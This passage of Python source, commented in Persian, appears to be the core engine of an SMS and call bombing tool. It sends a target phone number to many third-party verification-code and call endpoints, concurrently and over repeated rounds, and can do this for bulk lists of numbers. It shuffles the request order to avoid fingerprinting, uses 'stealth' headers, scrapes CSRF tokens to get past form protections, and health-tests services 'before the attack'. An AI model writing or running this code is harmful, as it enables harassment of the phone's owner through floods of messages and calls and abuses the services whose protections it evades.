        self._repo = _ServiceRepository(self.config)
        self._db = _Database(self.config.db_file)
        self._transport = _Transport(self.config)
        self._cancel = threading.Event()
        self._host_sems: dict[str, threading.Semaphore] = {}
        self._host_lock = threading.Lock()
        self._page_cache: dict[str, tuple[float, str]] = {}
        self._closed = False

    # ------------------------------ چرخهٔ عمر ------------------------------ #
    def __enter__(self) -> "Engine":
        return self

    def __exit__(self, *exc: Any) -> None:
        self.close()

    def close(self) -> None:
        if self._closed:
            return
        self._closed = True
        self._transport.close()
        self._db.close()

    # ------------------------------ رویدادها ------------------------------ #
    def _emit(self, event: str, data: dict[str, Any]) -> None:
        if self._on_event is None:
            return
        try:
            self._on_event(event, data)
        except Exception:  # noqa: BLE001
            LOG.debug("خطای callback رویداد", exc_info=True)

    # ------------------------------ سرویس‌ها ------------------------------ #
    def refresh_services(self, force: bool = True) -> int:
        """دریافت آخرین فهرست از GitHub. در خطا از کش استفاده می‌شود."""
        try:
            count = self._repo.refresh(force=force)
        except ServiceFetchError as exc:
            self._emit("fetch_fail", {"error": str(exc)})
            raise
        self._emit("loaded", {"count": count, "meta": self._repo.meta})
        return count

    def services(
        self,
        *,
        type: str | None = None,  # noqa: A002
        category: str | None = None,
        include_disabled: bool = False,
        include_legacy: bool = False,
        verified_only: bool = False,
        service_ids: Iterable[str] | None = None,
    ) -> list[ServiceEndpoint]:
        """فهرست سرویس‌ها با فیلترهای انتخابی."""
        items = list(self._repo.services())
        if service_ids is not None:
            wanted = {str(s) for s in service_ids}
            items = [s for s in items if s.id in wanted]
        if type:
            items = [s for s in items if s.type == type]
        if category:
            items = [s for s in items if s.category == category]
        if not include_disabled:
            items = [s for s in items if s.enabled]
        if not include_legacy:
            items = [s for s in items if not s.legacy]
        if verified_only:
            items = [s for s in items if s.verified]
        return items

    def service(self, service_id: str) -> ServiceEndpoint:
        return self._repo.get(service_id)

    def categories(self) -> list[dict[str, Any]]:
        """دسته‌بندی‌ها با شمارش، جدا برای sms و call."""
        buckets: dict[str, dict[str, int]] = {}
        for svc in self._repo.services():
            if not svc.enabled:
                continue
            row = buckets.setdefault(svc.category, {"sms": 0, "call": 0})
            row[svc.type] = row.get(svc.type, 0) + 1
        return [
            {"category": c, "sms": v["sms"], "call": v["call"], "total": v["sms"] + v["call"]}
            for c, v in sorted(buckets.items(), key=lambda kv: -(kv[1]["sms"] + kv[1]["call"]))
        ]

    def meta(self) -> dict[str, Any]:
        return self._repo.meta

    def count(self, *, type: str | None = None, include_disabled: bool = False) -> int:  # noqa: A002
        return len(self.services(type=type, include_disabled=include_disabled, include_legacy=True))

    def rejected_services(self) -> list[str]:
        return list(self._repo.rejected)

    def last_fetch_error(self) -> str | None:
        return self._repo.last_error

    # ------------------------------ ارسال ------------------------------ #
    def send(
        self,
        phone: str,
        *,
        service_ids: Sequence[str] | None = None,
        types: Sequence[str] = ("sms", "call"),
        rounds: int = 1,
        shuffle: bool = True,
        concurrency: int | None = None,
        delay: tuple[float, float] | None = None,
        include_disabled: bool = False,
        include_legacy: bool = False,
        verified_only: bool = False,
        max_services: int | None = None,
        stop_on_empty: bool = True,
        progress: Callable[[int, int, SendResult], None] | None = None,
        mark_test: bool = False,
    ) -> AttackReport:
        """
        ارسال به مجموعه‌ای از سرویس‌ها.

        پارامترها:
            phone: هر قالب معتبر شماره.
            service_ids: اگر داده شود فقط همان‌ها.
            types: زیرمجموعهٔ {"sms","call"}.
            rounds: تعداد دور تکرار روی کل مجموعه.
            shuffle: ترتیب تصادفی برای کاهش انگشت‌نگاری.
            concurrency: بازنویسی هم‌زمانی.
            delay: بازهٔ تأخیر تصادفی بین ارسال‌ها (ثانیه).
            max_services: سقف تعداد سرویس در هر دور.
            progress: callback(done, total, result).
            mark_test: ثبت نتیجه در جدول سلامت.
        """
        normalized = normalize_phone(phone)
        self._cancel.clear()

        wanted_types = {t for t in types if t in SERVICE_TYPES} or set(SERVICE_TYPES)
        pool: list[ServiceEndpoint] = []
        if service_ids is not None:
            for sid in service_ids:
                svc = self.service(sid)
                if svc.type in wanted_types:
                    pool.append(svc)
        else:
            for svc in self.services(
                include_disabled=include_disabled,
                include_legacy=include_legacy,
                verified_only=verified_only,
            ):
                if svc.type in wanted_types:
                    pool.append(svc)

        if max_services:
            pool = pool[: max(1, max_services)]
        if stop_on_empty and not pool:
            raise ServiceNotFoundError("هیچ سرویسی با فیلترهای داده‌شده یافت نشد")

        rounds = max(1, int(rounds))
        lo, hi = delay if delay is not None else (self.config.delay_min, self.config.delay_max)
        workers = max(1, int(concurrency or self.config.concurrency))

        batch_id = _uuid.uuid4().hex
        report = AttackReport(
            phone=normalized,
            batch_id=batch_id,
            started_at=datetime.now(timezone.utc).isoformat(timespec="seconds"),
        )
        total = len(pool) * rounds
        self._emit("send_start", {"phone": normalized, "batch_id": batch_id, "total": total})

        done = 0
        with ThreadPoolExecutor(max_workers=workers) as executor:
            futures = []
            for rnd in range(rounds):
                order = list(pool)
                if shuffle:
                    random.shuffle(order)
                for idx, svc in enumerate(order):
                    if self._cancel.is_set():
                        report.cancelled = True
                        break
                    if futures and hi > 0 and idx > 0:
                        time.sleep(random.uniform(max(0.0, lo), max(0.0, hi)))
                    futures.append(executor.submit(self._run_one, svc, normalized, batch_id, mark_test))
                if self._cancel.is_set():
                    break

            for fut in as_completed(futures):
                try:
                    result = fut.result()
                except Exception as exc:  # noqa: BLE001
                    LOG.exception("خطای غیرمنتظره در اجرای سرویس: %s", exc)
                    continue
                report.results.append(result)
                done += 1
                if progress is not None:
                    try:
                        progress(done, total, result)
                    except Exception:  # noqa: BLE001
                        pass
                self._emit("send_result", result.as_dict())

        report.finished_at = datetime.now(timezone.utc).isoformat(timespec="seconds")
        self._emit("send_done", report.as_dict())
        return report

    def send_sms(self, phone: str, **kwargs: Any) -> AttackReport:
        kwargs.pop("types", None)
        return self.send(phone, types=("sms",), **kwargs)

    def send_call(self, phone: str, **kwargs: Any) -> AttackReport:
        kwargs.pop("types", None)
        return self.send(phone, types=("call",), **kwargs)

    def send_bulk(
        self,
        phones: Sequence[str],
        *,
        phone_concurrency: int = 1,
        **kwargs: Any,
    ) -> list[AttackReport]:
        """
        ارسال به چند شماره. شماره‌های تکراری حذف می‌شوند.
        phone_concurrency هم‌زمانی بین شماره‌ها را کنترل می‌کند.
        """
        unique: list[str] = []
        seen: set[str] = set()
        for p in phones:
            try:
                n = normalize_phone(p)
            except InvalidPhoneError:
                continue
            if n not in seen:
                seen.add(n)
                unique.append(n)
        if not unique:
            raise InvalidPhoneError("هیچ شمارهٔ معتبری در ورودی نیست")

        reports: list[AttackReport] = []
        if phone_concurrency <= 1:
            for p in unique:
                reports.append(self.send(p, **kwargs))
            return reports

        with ThreadPoolExecutor(max_workers=phone_concurrency) as ex:
            futures = [ex.submit(self.send, p, **kwargs) for p in unique]
            for fut in futures:
                reports.append(fut.result())
        return reports

    def cancel(self) -> None:
        """توقف ارسال‌های در جریان (کارهای جدید دیگر ثبت نمی‌شوند)."""
        self._cancel.set()

    # ------------------------------ تست ------------------------------ #
    def test_service(self, service_id: str, phone: str = DEFAULT_TEST_PHONE) -> SendResult:
        """تست یک سرویس و ثبت در سلامت."""
        svc = self.service(service_id)
        normalized = normalize_phone(phone)
        return self._run_one(svc, normalized, f"test-{_uuid.uuid4().hex[:8]}", True)

    def test_services(
        self,
        phone: str = DEFAULT_TEST_PHONE,
        *,
        service_ids: Sequence[str] | None = None,
        types: Sequence[str] = ("sms",),
        limit: int | None = None,
        concurrency: int = 6,
        progress: Callable[[int, int, SendResult], None] | None = None,
    ) -> list[SendResult]:
        """تست گروهی پیش از حمله؛ سرویس‌های سالم را مشخص می‌کند."""
        normalized = normalize_phone(phone)
        if service_ids is not None:
            items = [self.service(s) for s in service_ids]
        else:
            items = self.services(type=None)
            wanted = {t for t in types if t in SERVICE_TYPES} or set(SERVICE_TYPES)
            items = [s for s in items if s.type in wanted]
        if limit:
            items = items[: max(1, limit)]

        results: list[SendResult] = []
        total = len(items)
        done = 0
        with ThreadPoolExecutor(max_workers=max(1, concurrency)) as ex:
            futures = [
                ex.submit(self._run_one, s, normalized, f"test-{_uuid.uuid4().hex[:8]}", True)
                for s in items
            ]
            for fut in as_completed(futures):
                try:
                    res = fut.result()
                except Exception:  # noqa: BLE001
                    continue
                results.append(res)
                done += 1
                if progress is not None:
                    try:
                        progress(done, total, res)
                    except Exception:  # noqa: BLE001
                        pass
        results.sort(key=lambda r: (not r.ok, r.service_id))
        return results

    def healthy_services(
        self,
        *,
        type: str | None = None,  # noqa: A002
        min_success_rate: float = 0.6,
        min_samples: int = 1,
    ) -> list[ServiceEndpoint]:
        """سرویس‌هایی که در تست‌ها نرخ موفقیت کافی داشته‌اند."""
        stats = {h["service_id"]: h for h in self._db.health_all()}
        out: list[ServiceEndpoint] = []
        for svc in self.services(type=type):
            h = stats.get(svc.id)
            if not h:
                continue
            n = h["success_count"] + h["fail_count"]
            if n < min_samples:
                continue
            if n and (h["success_count"] / n) >= min_success_rate:
                out.append(svc)
        return out

    def health(self, service_id: str) -> dict[str, Any] | None:
        return self._db.health(service_id)

    def history(self, **kwargs: Any) -> list[dict[str, Any]]:
        return self._db.history(**kwargs)

    def stats(self) -> dict[str, Any]:
        return self._db.stats()

    # ------------------------------ هستهٔ ارسال ------------------------------ #
    def _host_slot(self, host: str) -> threading.Semaphore:
        with self._host_lock:
            sem = self._host_sems.get(host)
            if sem is None:
                sem = threading.Semaphore(max(1, self.config.per_host_concurrency))
                self._host_sems[host] = sem
            return sem

    def _run_one(self, svc: ServiceEndpoint, phone: str, batch_id: str, mark_test: bool) -> SendResult:
        with self._host_slot(svc.host):
            result = self._execute(svc, phone)
        try:
            self._db.record_send(batch_id, phone, result)
            if mark_test:
                self._db.record_health(result)
        except sqlite3.Error as exc:  # noqa: BLE001
            LOG.warning("ثبت در دیتابیس ناموفق بود: %s", exc)
        return result

    def _execute(self, svc: ServiceEndpoint, phone: str) -> SendResult:
        started = time.monotonic()
        mapping = format_phone(phone)
        mapping["uuid"] = str(_uuid.uuid4())

        try:
            url = _subst(svc.url, mapping)
            params = _deep_subst(svc.params, mapping) if svc.params else None
            body_kind = svc.body_kind
            payload = _deep_subst(svc.body, mapping) if body_kind in ("json", "raw") else None
            if body_kind == "form":
                payload = _deep_subst(svc.form, mapping)
        except (KeyError, TypeError) as exc:
            return SendResult(
                svc.id, svc.name, svc.type, False,
                error=f"خطای ساخت درخواست: {exc}",
                latency_ms=int((time.monotonic() - started) * 1000),
            )

        headers = _stealth_headers(svc.headers, self.config)
        params, payload = self._refresh_tokens(svc, url, headers, params, payload)

        expect = svc.expect or DEFAULT_EXPECT
        attempts = 0
        status: int | None = None
        text = ""
        error: str | None = None

        for attempt in range(self.config.retries + 1):
            attempts = attempt + 1
            try:
                resp = self._transport.request(
                    svc.method, url, headers=headers, params=params,
                    payload=payload, body_kind=body_kind,
                )
            except TransportError as exc:
                error = str(exc)
                if attempt < self.config.retries:
                    self._backoff(attempt)
                    continue
                break

            status, text = resp.status, resp.text
            if status in expect:
                if self.config.strict_body_check and _body_failed(text):
                    error = "پاسخ حاوی پیام خطا"
                else:
                    error = None
                break
            if status in RETRY_STATUS and attempt < self.config.retries:
                error = f"HTTP {status}"
                self._backoff(attempt, resp.headers.get("Retry-After"))
                continue
            error = f"HTTP {status}"
            break

        latency = int((time.monotonic() - started) * 1000)
        return SendResult(
            service_id=svc.id,
            service_name=svc.name,
            type=svc.type,
            ok=error is None,
            status=status,
            latency_ms=latency,
            attempts=attempts,
            error=error,
            snippet=_snippet(text, self.config.max_snippet),
        )

    def _backoff(self, attempt: int, retry_after: str | None = None) -> None:
        wait = 0.0
        if retry_after:
            try:
                wait = float(retry_after)
            except ValueError:
                wait = 0.0
        if wait <= 0:
            wait = min(self.config.backoff_max, self.config.backoff_base * (2 ** attempt))
            wait *= random.uniform(0.75, 1.35)
        time.sleep(min(wait, self.config.backoff_max + 2))

    # ------------------------------ CSRF ------------------------------ #
    def _needs_token_refresh(self, svc: ServiceEndpoint) -> list[str]:
        """کلیدهایی که مقدار ثابت‌شان باید تازه شود."""
        hint = bool(_CSRF_HINT_RE.search(svc.note))
        keys: list[str] = []
        containers: list[Mapping[str, Any]] = [svc.form, svc.params]
        if isinstance(svc.body, Mapping):
            containers.append(svc.body)
        for container in containers:
            for key, value in container.items():
                if not isinstance(value, str) or "{" in value:
                    continue
                k = str(key)
                if k in ("digits", "_token", "__RequestVerificationToken") or (
                    hint and _TOKEN_FIELD_RE.search(k)
                ):
                    keys.append(k)
        return sorted(set(keys))

    def _page_html(self, url: str) -> str | None:
        parsed = urlparse(url)
        if not parsed.scheme:
            return None
        base = f"{parsed.scheme}://{parsed.netloc}/"
        now = time.time()
        cached = self._page_cache.get(base)
        if cached and now - cached[0] < 60:
            return cached[1]
        headers = _stealth_headers(
            {"Accept": "text/html,application/xhtml+xml,*/*;q=0.8"}, self.config
        )
        try:
            resp = self._transport.request(
                "GET", base, headers=headers, params=None, payload=None, body_kind="none"
            )
        except TransportError:
            return None
        if resp.status >= 400:
            return None
        self._page_cache[base] = (now, resp.text)
        return resp.text

    def _refresh_tokens(
        self,
        svc: ServiceEndpoint,
        url: str,
        headers: MutableMapping[str, str],
        params: MutableMapping[str, Any] | None,
        payload: Any,
    ) -> tuple[MutableMapping[str, Any] | None, Any]:
        keys = self._needs_token_refresh(svc)
        if not keys:
            return params, payload
        html = self._page_html(url)
        if not html:
            return params, payload

        token = None
        for pattern in _CSRF_PATTERNS:
            match = pattern.search(html)
            if match:
                token = match.group(1)
                break
        if not token:
            return params, payload

        for key in keys:
            if isinstance(payload, MutableMapping) and key in payload:
                payload[key] = token
            if isinstance(params, MutableMapping) and key in params:
                params[key] = token
            if key.lower() in ("csrf", "csrf_token", "x-csrf-token"):
                headers["X-CSRF-Token"] = token
        return params, payload


# --------------------------------------------------------------------------- #
# اجرای مستقیم (بدون UI) برای دود-تست
# --------------------------------------------------------------------------- #
def _main() -> None:  # pragma: no cover
    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
    with Engine() as eng:
        n = eng.count(include_disabled=False)
        print(json.dumps(
            {
                "loaded": n,
                "sms": eng.count(type="sms"),
                "call": eng.count(type="call"),
                "meta": eng.meta().get("version"),
                "rejected": len(eng.rejected_services()),
            },
            ensure_ascii=False,
            indent=2,
        ))


if __name__ == "__main__":  # pragma: no cover
    _main()